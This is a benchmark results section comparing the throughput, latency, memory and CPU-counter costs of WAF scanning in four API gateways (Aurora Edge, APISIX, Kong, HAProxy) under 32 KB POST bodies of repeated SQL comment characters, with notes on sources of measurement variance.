Workload: `POST /api/v1/events` (`wrk -t4 -c256`), `32,768 B` `text/plain` POST bodies rotating across `string.rep("#", 32768)`, `string.rep("/*", 16384)`, and `string.rep("-", 32768)` (`0` non-2xx responses, `0` socket errors across all four gateways). All `(±X.X%)` and `(±X.XX pp)` deltas are computed strictly against each gateway's own **Phase 1B (32 KB Raw POST, WAF Disabled)** baseline at identical concurrency (`-t4 -c256`) and byte framing.

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median, vs P1B 32KB Raw)** | | | | |
| Throughput (`req/s`) | **11,314.0** (-48.1%) | **17,767.1** (-3.3%) | **9,802.7** (-42.8%) | **10,931.5** (-47.2%) |
| Latency P50 (`ms`) | 22.02 (+92.1%) | 14.06 (+3.5%) | 24.37 (+66.2%) | 23.39 (+94.6%) |
| Latency P90 (`ms`) | 29.05 (+94.4%) | 18.76 (+6.7%) | 34.90 (+89.2%) | 29.61 (+85.3%) |
| Latency P99 (`ms`) | 36.42 (+94.9%) | 24.75 (+6.1%) | 57.26 (+122.4%) | 35.59 (+75.8%) |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 73.7 (+12.6%) | 241.9 (+2.8%) | 1,531.3 (+6.5%) | 44.0 (+7.3%) |
| Guest CPU User / Sys / SoftIRQ (`%`) | 48.6% / 16.4% / 15.5% | 23.1% / 27.7% / 18.5% | 47.9% / 16.4% / 15.7% | 45.3% / 16.1% / 14.9% |
| KVM Host CPU Steal (`%st`) | 11.84% | 14.58% | 11.70% | 10.54% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 2.02 | 0.00 / 2.00 | 0.00 / 2.01 | 0.02 / 0.01 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 802,748.6 (+167.6%) | 452,730.5 (+5.8%) | 962,025.2 (+103.1%) | 782,334.2 (+153.6%) |
| `instructions / req` | 1,307,216.9 (+829.8%) | 192,843.2 (+4.5%) | 1,020,440.1 (+380.7%) | 1,310,685.8 (+827.9%) |
| `user / kernel` insns/req | 1,051,345 / 134,128 | 70,003 / 122,877 | 771,248 / 156,054 | 1,059,179 / 130,930 |
| `IPC` (`insn / cycle`) | 1.628 | 0.426 | 1.061 | 1.675 |
| Kernel Cycles Share (`cycles:k %`) | 38.85% (-48.33 pp) | 64.20% (-0.78 pp) | 39.59% (-21.45 pp) | 39.33% (-36.77 pp) |
| Branch Miss Rate (`%`) | 0.12% (-1.33 pp) | 1.61% (-0.25 pp) | 0.86% (-1.18 pp) | 0.15% (-1.11 pp) |
| L1-dcache Load Miss Rate (`%`) | 3.36% (-13.57 pp) | 18.39% (+0.63 pp) | 8.02% (-9.23 pp) | 4.82% (-16.62 pp) |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 6.18 (-11.4%) | 6.65 (-1.4%) | 6.43 (-3.0%) | 4.87 (+3.3%) |
| `epoll_wait / req` | 0.08 | 0.14 | 0.05 | 0.22 |
| `read / recv* / req` | 2.60 | 2.78 | 2.71 | 1.93 |
| `write* / send* / req` | 1.74 | 1.84 | 1.80 | 1.87 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 80 | 37 | 157 | 0 |
| `irq:softirq_entry / req` | 4.15 | 2.34 | 4.48 | 4.32 |

**Sources of Measurement Variance / Error (Phase 3B):**
- **Full Anti-Evasion Stage B Execution vs Regex-Only / URI-Only Scanning**: Because `100%` of Phase 3B payloads consist exclusively of SQL comment delimiters (`#`, `/*`, `--`), Aurora `waf_lite` triggers its full Stage B SQL comment-stripping and normalization pass on every 32 KB body (`11,314.0 RPS`, `-48.1%` vs P1B, `1,307,216.9 insns/req` vs `140,584.1` in P1B, `P99 36.42 ms`, `RSS 73.7 MiB`, `mm = 80`), demonstrating bounded linear `O(N)` scaling in its 32 KiB TLS scratch buffer without quadratic timeout collapse or heap growth.
- **Peer Scanning Cost vs Detection Trade-off**: Against their respective `P1B` 32 KB raw baselines, APISIX `uri-blocker` changed by `-3.3%` (`17,767.1 RPS` vs `18,371.2 RPS`) because it skips POST bodies entirely; Kong `injection-protection` changed by `-42.8%` (`9,802.7 RPS` vs `17,127.9 RPS`, `1,020,440.1 insns/req`) running raw PCRE without SQL comment stripping; and HAProxy changed by `-47.2%` (`10,931.5 RPS` vs `20,712.5 RPS`, `1,310,685.8 insns/req`) running `option http-buffer-request` + `url_dec(1),lower` + regex without SQL comment stripping (both Kong and HAProxy leaked SQL-comment evasion vectors `V06`, `V07`, and `V08` in Section 4.2).
- **KVM Steal & Shared Load/Origin Host**: Guest CPU steal in Phase 3B ranged from `10.54%` to `14.58%`. Both `wrk` and the `:8081` origin share `4` vCPUs on `velda-obs`, though standalone origin verification (`114,444.7 RPS` at 32 KB POST) remained more than `5x` above all proxied throughputs.
